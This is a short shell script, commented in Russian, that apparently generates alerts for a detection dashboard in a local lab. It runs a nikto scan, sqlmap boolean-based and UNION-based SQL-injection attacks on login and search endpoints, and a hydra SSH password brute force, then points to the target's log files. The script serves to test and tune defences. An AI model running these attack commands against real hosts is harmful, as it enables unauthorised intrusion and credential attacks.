#!/bin/sh
# Комбинированный сценарий: nikto -> sqlmap -> hydra, по очереди,
# с паузами между шагами, чтобы на дашборде было видно, как алерты

set -e

TARGET_HOST="${TARGET_HOST:-127.0.0.1}"
TARGET_PORT="${TARGET_PORT:-8080}"          
TARGET_SSH_PORT="${TARGET_SSH_PORT:-2222}"
SSH_USER="${SSH_USER:-test_user}"             
WORDLIST="${WORDLIST:-wordlists/wrong_passwords.txt}"
TARGET_SSH_HOST="${TARGET_SSH_HOST:-127.0.0.1}"

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

echo "======================================================"
echo " Комбинированная атака: ${BASE_URL} и SSH :${TARGET_SSH_PORT}"
echo "======================================================"

echo
echo "--- Шаг 1/4: сканирование путей и конфигурации (nikto) ---"
perl nikto/program/nikto.pl -h "${BASE_URL}" -Tuning 123 || true
sleep 10

echo
echo "--- Шаг 2/4: SQL-инъекция (Boolean-based) ---"
sqlmap -u "${BASE_URL}/api/login" \
  --data="login=test&password=test" \
  --flush-session --batch --level=3 --risk=3 --technique=B --skip-heuristics --ignore-code=403,401 || true
sleep 10

echo
echo "--- Шаг 3/4: SQL-инъекция (UNION-based) ---"
sqlmap -u "${BASE_URL}/api/search?login=test"\
  --flush-session --batch --level=3 --risk=3 --technique=U --skip-heuristics --ignore-code=403,401 || true
sleep 10

echo "--- Шаг 4/4: перебор пароля по SSH (hydra) ---"
hydra -l "${SSH_USER}" -P "${WORDLIST}" -t 4 -w 5 \
  "ssh://${TARGET_SSH_HOST}:${TARGET_SSH_PORT}" || true

echo
echo "======================================================"
echo " Готово. Проверить алерты: /var/log/target/access.log /var/log/target_ssh/auth.log"
echo "======================================================"

